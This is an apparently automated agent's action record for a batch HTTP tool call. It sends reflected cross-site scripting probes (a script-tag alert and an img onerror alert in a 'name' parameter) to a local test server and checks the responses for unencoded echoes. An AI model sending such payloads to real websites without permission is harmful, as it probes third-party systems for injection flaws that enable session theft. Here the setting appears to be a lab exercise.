# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, check response bodies for reflected unencoded XSS payloads","directly_call_identifier":"get_xss_reflection_test","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32857","concurrent":4,"max-body-size":8192,"method":"GET","paths":"/?name=%3Cscript%3Ealert('XSS')%3C/script%3E\n/?name=%22%3E%3Cimg%20src=x%20onerror=alert('XSS')%3E\n/page?name=%3Cscript%3Ealert('XSS')%3C/script%3E\n/page?name=%22%3E%3Cimg%20src=x%20onerror=alert('XSS')%3E","timeout":10}}
```

